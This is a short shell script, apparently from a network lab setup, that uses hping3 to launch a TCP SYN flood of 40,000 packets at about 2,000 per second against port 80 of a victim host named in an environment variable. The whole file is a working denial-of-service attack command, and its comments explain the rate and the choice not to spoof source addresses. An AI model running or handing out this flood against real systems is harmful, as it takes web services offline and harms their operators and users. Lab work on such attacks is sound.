#!/bin/sh
# TCP SYN flood against the victim's web server with hping3: 40,000 SYNs at
# ~2,000/s from rotating source ports. The source address is the attacker's
# own: the lab bridge is internal, and random spoofed sources would make the
# victim answer to addresses that do not exist.
set -u
T=${VICTIM:?VICTIM not set}
COUNT=${SYN_COUNT:-40000}
hping3 -q -S -p 80 -i u500 -c "$COUNT" "$T" || true
